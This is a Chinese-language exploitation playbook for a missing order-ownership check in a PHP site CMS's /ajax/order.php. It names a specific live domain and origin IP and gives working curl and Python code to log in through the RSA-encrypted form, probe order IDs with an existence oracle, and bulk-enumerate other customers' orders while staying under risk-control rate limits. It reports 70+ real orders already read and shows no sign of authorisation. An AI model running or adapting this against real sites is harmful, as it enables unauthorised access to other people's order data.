# 站群 CMS（PHP）/ajax/order.php 订单归属校验缺失

## 0. 指纹与适用面

命中条件（任一即可先怀疑）：

- 会员中心：`/account/login.php`、`/account/logined.php`（登录页 HTML 内含 `name='safe_token' value='<hex>'` 与 `var modulus/exponent`，RSA1024 前端加密）
- 认证 Cookie 名形如 `77c4_ru`，值是 `base64("uid@md5(...)")`
- 会员订单页 `/order/index.php` 渲染 `<table id="orders-list">`（列：项目名称/支付方式/总价/状态/操作）
- 存在 `/ajax/order.php`，按 `action` 分发：
  - `action=refund`：只读，渲染订单详情（商品名、数量）
  - `action=refunds`：写，提交退款申请
  - `action=cardcode`：只读，按 `id` + `cid` 查订单下的代金券/卡密
- 同一程序族常见后台 `/admin/login.php` + `/authcode.php`

根因：`/ajax/order.php` 收到 `id` 后直接按数值查订单表，**未把查询条件限定为 `$_SESSION` 当前会员的 uid**，因此任意会员都能读到全站订单（含其他店铺）。

## 1. 前置条件

1. 一个自助注册的会员账号（免费即可，无需特权；注册后可用同族 `/account/settings.php` 改密等）。
2. 能直连源站：
   - `curl --noproxy '*' --resolve <domain>:443:<源站IP>`
   - python `requests(..., trust_env=False)` 或 socket 固定解析
   多 A 记录时先挑可用节点（常见现象：某节点全 502）。
3. 速率 ≤3 req/s，避免触发风控。

## 2. 取得会员会话

```bash
HOST=qiankunimage.com
IP=120.79.217.133
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
C="curl -sk --noproxy '*' --resolve $HOST:443:$IP -A $UA"

# 2.1 取 safe_token 与 RSA 公钥（modulus/exponent，RSA1024）
$C "https://$HOST/account/logined.php" -o logined.html
grep -oE "name=['\"]safe_token['\"] value=['\"][0-9a-f]+" logined.html
grep -oE "var (modulus|exponent)\s*=\s*['\"][^'\"]+" logined.html
```

```python
# 2.2 RSA PKCS#1 v1.5 加密用户名/密码后登录
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
import base64, requests

modulus = int(<从 logined.html 取到的 modulus>, 16)
exponent = int(<exponent>)
pub = RSA.construct((modulus, exponent))
enc = lambda s: PKCS1_v1_5.new(pub).encrypt(s.encode()).hex()

s = requests.Session(); s.trust_env = False
r = s.post(f"https://{HOST}/account/login.php?a=ajax", data={
    "email": enc("<用户名>"),
    "password": enc("<口令>"),
    "auto_login": "1",
    "safe_token": "<safe_token>",
}, timeout=15, verify=False)
print(r.status_code, s.cookies.get_dict())   # 期望拿到 77c4_ru
```

> 拿到 `77c4_ru` 后 base64 解出形如 `1427965@07d4fe...`，前缀即当前 uid。

## 3. 判定越权（三步）

### 3.1 自查订单为空（排除"本来就有"）

```bash
$C -H "Cookie: 77c4_ru=<REDACTED_COOKIE>" "https://$HOST/order/index.php" -o me.html
# 看 <table id="orders-list"> 是否只有表头、无数据行
```

### 3.2 读一条"绝不可能属于自己"的订单

```bash
# 新注册 uid 不可能拥有早期/别人的订单号（实测段 144001-144090）
$C -H "Cookie: 77c4_ru=<REDACTED_COOKIE>" \
   "https://$HOST/ajax/order.php?action=refund&id=144001"
# 期望：HTTP 200，HTML 内含「商品：<名称> 数量：<n>」
```

判据：

| 请求 | 响应 | 含义 |
|---|---|---|
| `action=refund&id=<存在的他人订单>` | 200，渲染「商品：… 数量：…」 | **越权成立** |
| `action=refund&id=0` 或 `&id=<不存在>` | 200，但商品字段为空 | 否定基准 |
| `action=refund&id=<N>` 无 Cookie | 302 → `http://<host>/manage/login.php` | 只是要"任意会员"，不是要"本单主人" |

### 3.3 存在性 oracle（可选，快速定位有效 id）

```bash
for i in 1 2 3 6 10 100; do
  printf "%s\t" $i
  $C -H "Cookie: 77c4_ru=<REDACTED_COOKIE>" \
     "https://$HOST/ajax/order.php?action=cardcode&id=$i&cid=1"
  echo
done
```

- `{"error":0,"data":{"data":"代金券不存在","type":"alert"}}` → **订单存在**（已越过归属校验，只差一个有效 `cid` 才能读卡密内容）
- `{"error":0,"data":{"data":"订单记录不存在","type":"alert"}}` → 订单不存在

两种回显长度也不同（实测 81B vs 87B），批量时可直接按长度分流。

## 4. 批量枚举（只读取证）

```python
import requests, re, time
s = requests.Session(); s.trust_env = False
s.cookies.set("77c4_ru", "<REDACTED_COOKIE>", domain=HOST)
hits = []
for oid in range(144001, 144091):
    r = s.get(f"https://{HOST}/ajax/order.php?action=refund&id={oid}",
              timeout=15, verify=False)
    m = re.search(r"商品：\s*([^<\s][^<]*?)\s*数量：\s*(\d+)", r.text)
    if m:
        hits.append((oid, m.group(1)[:40], m.group(2)))
        print(oid, m.group(1)[:40], m.group(2))
    time.sleep(0.35)          # ≤3 req/s
print("hits:", len(hits))
```

实测 144001-144090 命中 70+ 条真实订单：多店铺混合（果蔬 韭菜/黄晶梨、家电 美的豆浆机/智客S9手机、服饰 艾嘉蚕蛹蛋白养生裤、图书、烟具等），数量字段完整。足以证明"全站订单"而不仅是"同店铺"。

## 5. 常见失败原因与边界

- **无 Cookie**：302 到 `/manage/login.php` —— 不要把"需要登录"误判为"有归属校验"，关键是有会话但读到了别人的单。
- **代理未关**：返回代理页/假 200，务必 `--noproxy '*'` / `trust_env=False`。
- **节点 502**：同域名多 A 记录，换 `--resolve` 的 IP 重试。
- **`id` 被 `intval()`**：`id=1.9`、`id=1'` 都返回 `id=1` 的数据，说明参数被强转，**这里没有 SQLi**，不要浪费时间。
- **写口 `action=refunds`**：多数站全局开关关闭，`POST action=refunds&id=<N>` body `reason=&order_id=<N>` → `{"result":2,"msg":"没有开启会员中心自主申请退款"}`（105B），开关判断先于订单处理，无法用越权订单提退款。
- **未读到卡密内容**：`action=cardcode` 需要有效 `cid`，本轮枚举 `cid=0/1..10/100/144024` 均为「代金券不存在」，即"订单存在但代金券为空"；越权读卡密内容是**未证实**的延伸假设，报告时按"缺口"而非"已得手"表述。
- 影响定级：仅泄露商品名 + 数量（订单存在性 + 消费偏好），不直接含 PII 与金额，故 medium；若站点订单号含手机号/地址则升级。

## 6. 一句话复现链

自注册会员 → `/account/logined.php` 取 safe_token+RSA → `/account/login.php?a=ajax` 换 `77c4_ru` → `/order/index.php` 确认自己无单 → `/ajax/order.php?action=refund&id=<他人订单号>` 读出商品与数量。